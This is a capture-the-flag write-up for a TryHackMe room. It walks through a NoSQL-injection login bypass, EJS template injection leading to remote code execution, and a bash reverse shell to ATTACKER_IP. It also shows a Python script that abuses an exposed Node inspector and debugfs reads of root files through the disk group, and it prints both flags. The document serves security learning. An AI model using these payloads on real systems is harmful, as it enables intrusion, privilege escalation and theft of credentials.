# **Do Not Disturb**

Room: https://tryhackme.com/room/hh-donotdisturb-84a45644

Author: xG//05t
Date: August 02, 2026

> **Note:** This document is an after-action record produced for professional development and authorized lab practice only. All activity described was performed against a TryHackMe target provisioned for the engagement.

## **Summary**

The Byte Lotus "Poolside" reservation platform is a Node.js/Express app exposing only SSH (22) and HTTP (80). Authentication is backed by a NeDB datastore that passes user-supplied `username` and `password` straight into a query object, so a NoSQL operator injection (`password[$ne]=null`) bypasses the login entirely. Landing in the staff console grants access to an EJS confirmation-template feature that renders attacker-controlled input server side, giving template injection and then remote code execution as the `poolside` service account. The user flag sits in that account's home directory.

Privilege escalation runs through a second service account, `pipelinesvc`, which runs a telemetry processor with the Node inspector (`--inspect`) left bound to loopback. Attaching to that inspector from the `poolside` shell yields code execution as `pipelinesvc`. That account is a member of the `disk` group, so `debugfs` reads the root flag directly off the raw ext4 block device without ever becoming root.

The three moves map cleanly onto the briefing: a warm session claimed by a stranger (auth bypass), a shell answering on the beach (SSTI RCE), and a wallet signing a transaction its owner never authorised (disk-group raw block read).

## **Attack Chain**

```
recon (22, 80: Express "Byte Lotus Poolside")
  -> NoSQL injection on /login  (username=attendant&password[$ne]=null)
     -> staff console session (role: staff)
        -> EJS SSTI in /staff/preview template field  (<%= 7*7 %> -> 49)
           -> RCE as poolside (uid 996)  [reverse shell over 443, USER FLAG]
              -> Node inspector on 127.0.0.1:9229 (pipelinesvc processor.js)
                 -> CDP Runtime.evaluate -> code exec as pipelinesvc (group: disk)
                    -> debugfs raw read of /dev/nvme0n1p1  [ROOT FLAG]
```

## **1. Recon**

`rustscan` piped into `nmap` service/script scan against the target found two open ports.

```
rustscan -a 10.65.154.201 --ulimit 5000 -- -n -Pn -sV -sC
```

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Node.js (Express middleware)
|_http-title: Byte Lotus - Poolside
```

The landing page at port 80 is a login form posting to `/login` with `username` and `password` fields. Content discovery with `feroxbuster` surfaced `/staff` returning `403 Staff access only`, along with `/logout`, confirming a real auth middleware guarding a staff area rather than a missing route.

```
feroxbuster -u http://10.65.154.201 -x js,json -t 65
```

```
302  GET  /logout => /
200  GET  /
403  GET  /staff
```

## **2. NoSQL Injection Auth Bypass**

A standard `test:test` login returned `401 Invalid credentials` and set no cookie. A username-enumeration sweep across the known Byte Lotus roster (`patch`, `ponzi`, `vibe`, `lambo`, `vera`, `attendant`, `concierge`) returned identical `401 2171`-byte responses for every candidate, ruling out a valid-username oracle.

The app is Express, commonly paired with a document store. Sending the `password` field as a query operator instead of a string tests whether user input reaches the query object unsanitised.

```
curl -s -d "username[\$ne]=null&password[\$ne]=null" http://10.65.154.201/login \
  -o /dev/null -w "%{http_code}\n"
```

The response changed from `401` to `302`, confirming the injection succeeds. The datastore seeds two records:

```
{ username: 'guest',     password: 'sunshine',    role: 'guest' }
{ username: 'attendant', password: <random hex>,  role: 'staff' }
```

`$ne: null` matches both records, and NeDB's `findOneAsync` returns whichever it reaches first with no ordering guarantee. A bare `$ne` injection sometimes logs in as `guest` (which fails the staff check). Pinning the username to the staff record makes it deterministic.

```
curl -s -c cookies.txt -b cookies.txt \
  -d "username=attendant&password[\$ne]=null" http://10.65.154.201/login

curl -s -b cookies.txt http://10.65.154.201/staff | grep -i "signed in"
```

```
Signed in as attendant. Customise the guest booking-confirmation message below.
```

## **3. EJS Server-Side Template Injection**

The staff console renders a "confirmation template" through EJS, using `<%= guest %>` for personalisation. The template body itself is passed to `ejs.render()`, so the whole field is attacker-controlled EJS. A math probe confirms evaluation.

```
curl -s -b cookies.txt --data-urlencode 'template=<%= 7*7 %>' \
  http://10.65.154.201/staff/preview
```

The preview block returned `49`. EJS templates run in a context with access to the Node globals, so the standard `child_process` require chain turns this into command execution.

```
curl -s -b cookies.txt --data-urlencode \
  'template=<%= global.process.mainModule.require("child_process").execSync("id").toString() %>' \
  http://10.65.154.201/staff/preview
```

```
uid=996(poolside) gid=996(poolside) groups=996(poolside)
```

## **4. Reverse Shell and User Flag**

Started a listener with `penelope` on 443, then delivered a bash reverse shell through the same SSTI primitive.

```
penelope -i tun0 -p 443
```

```
curl -s -b cookies.txt --data-urlencode \
  'template=<%= global.process.mainModule.require("child_process").execSync("bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1\"").toString() %>' \
  http://10.65.154.201/staff/preview
```

The callback landed as `poolside` (uid 996) in `/opt/poolside`. The user flag is in the account home directory.

```
cat /home/poolside/user.txt
```

```
THM{w4rm_s3ss10n_h1j4ck3d}
```

Review of `/opt/poolside/app.js` confirmed the datastore is in-memory NeDB with the `attendant` password randomly generated at boot, so there are no static app credentials to recover. The privilege escalation path is elsewhere.

## **5. Exposed Node Inspector -> pipelinesvc**

Enumeration surfaced a second service account, `pipelinesvc`, running a telemetry processor with the Node inspector left attached and bound to loopback.

```
ps aux | grep -- --inspect | grep -v grep
```

```
pipelin+  595  /usr/bin/node --inspect=127.0.0.1:9229 processor.js
```

```
ss -tlnp
```

```
tcp LISTEN 127.0.0.1:9229
tcp LISTEN *:80
```

The inspector's HTTP side lists the live debug session, including the WebSocket URL and the per-boot session UUID.

```
curl -s http://127.0.0.1:9229/json/list
```

```
"url": "file:///opt/pipelinesvc/telemetry/processor.js",
"webSocketDebuggerUrl": "ws://127.0.0.1:9229/3f8a0147-bc61-4406-a280-f611b39f0aa4"
```

The Node inspector speaks the Chrome DevTools Protocol over WebSocket. The target has no `wscat`, `websocat`, or Python `websockets` library, and uploading a binary to the box is undesirable. Python 3 is present, so the minimal WebSocket needed to send one CDP message and read the replies was hand-rolled. The `Runtime.evaluate` method runs an expression in the target process context, and the same `child_process` require chain used in the SSTI turns that eval into shell exec.

```python
# /tmp/cdp_inspector_exec.py
import socket, base64, os, json, struct, urllib.request

# 1. Ask the inspector's HTTP side for its live debug session (UUID changes each restart)
info = json.load(urllib.request.urlopen('http://127.0.0.1:9229/json/list'))
path = info[0]['webSocketDebuggerUrl'].split('127.0.0.1:9229', 1)[1]

# 2. Open a raw socket and do the WebSocket upgrade handshake by hand
s = socket.create_connection(('127.0.0.1', 9229))
key = base64.b64encode(os.urandom(16)).decode()
s.send(("GET %s HTTP/1.1\r\nHost: 127.0.0.1:9229\r\nUpgrade: websocket\r\n"
        "Connection: Upgrade\r\nSec-WebSocket-Key: %s\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n" % (path, key)).encode())
r = b""
while b"\r\n\r\n" not in r: r += s.recv(4096)

# 3. Frame + mask an outgoing text message (client frames must be masked)
def send(msg):
    d = msg.encode(); m = os.urandom(4); n = len(d); h = b'\x81'
    if n < 126: h += bytes([0x80 | n])
    elif n < 65536: h += bytes([0x80 | 126]) + struct.pack('>H', n)
    else: h += bytes([0x80 | 127]) + struct.pack('>Q', n)
    s.send(h + m + bytes(b ^ m[i % 4] for i, b in enumerate(d)))

# 4. Read + unframe an incoming message (server frames are not masked)
def recv():
    h = s.recv(2); n = h[1] & 0x7f
    if n == 126: n = struct.unpack('>H', s.recv(2))[0]
    elif n == 127: n = struct.unpack('>Q', s.recv(8))[0]
    buf = b""
    while len(buf) < n: buf += s.recv(n - len(buf))
    return buf.decode(errors='replace')

# 5. Tell the debugger to evaluate JS in the target process (the code-exec primitive)
expr = "process.mainModule.require('child_process').execSync('id').toString()"
send(json.dumps({"id": 1, "method": "Runtime.evaluate",
                 "params": {"expression": expr, "returnByValue": True}}))
for _ in range(4): print(recv())
```

```
python3 /tmp/cdp_inspector_exec.py
```

```
{"id":1,"result":{"result":{"type":"string","value":"uid=995(pipelinesvc) gid=995(pipelinesvc) groups=995(pipelinesvc),6(disk)\n"}}}
```

Code execution as `pipelinesvc`, and the account is a member of the `disk` group (gid 6).

## **6. Disk Group to Root Flag**

Membership in the `disk` group grants read/write on the raw block devices. `debugfs` walks the ext4 filesystem structure directly and does not honour file ownership or Unix permissions, so root-owned files are readable off the disk with no need to become root. First identify the device backing `/`, changing the `expr` line in the script and re-running each step.

```python
expr = "process.mainModule.require('child_process').execSync('df -h /; echo ---; ls -l /dev/disk/by-uuid/ 2>/dev/null; echo ---; lsblk 2>/dev/null').toString()"
```

```
/dev/root  20G  5.4G  14G  28% /
175c087c-0fe9-4d62-a38d-e5f8a66a5851 -> ../../nvme0n1p1
nvme0n1p1 259:1 0 20G 0 part /
```

Root partition is `/dev/nvme0n1p1`. Read the root flag straight off it (inner double quotes escaped for the `debugfs -R` argument).

```python
expr = "process.mainModule.require('child_process').execSync('debugfs -R \"cat /root/root.txt\" /dev/nvme0n1p1 2>/dev/null').toString()"
```

```
python3 /tmp/cdp_inspector_exec.py
```

```
{"id":1,"result":{"result":{"type":"string","value":"THM{r4w_d1sk_4cc3ss_w4s_t00_much}\n"}}}
```

```
THM{r4w_d1sk_4cc3ss_w4s_t00_much}
```

The same technique reads `/etc/shadow` off the disk if a crackable root hash is wanted for a persistent interactive shell, but it is not required for the flag.

## **Flags**

User: `THM{w4rm_s3ss10n_h1j4ck3d}`

Root: `THM{r4w_d1sk_4cc3ss_w4s_t00_much}`

## **Cleanup**

Removed the working script and any linpeas host-checker artifacts left in `/tmp` on the target.

```
rm -f /tmp/cdp_inspector_exec.py /tmp/linpeas_host_checker_*
```

## **Operator Notes**

Instance restarts reseed the NeDB store, rotate the target IP, rotate the inspector session UUID, and wipe `/tmp`. On any restart the login must be re-run, the reverse shell re-fired, and the CDP script re-dropped. The script reads the current UUID from `/json/list` at runtime, so it survives the UUID rotation without edits.
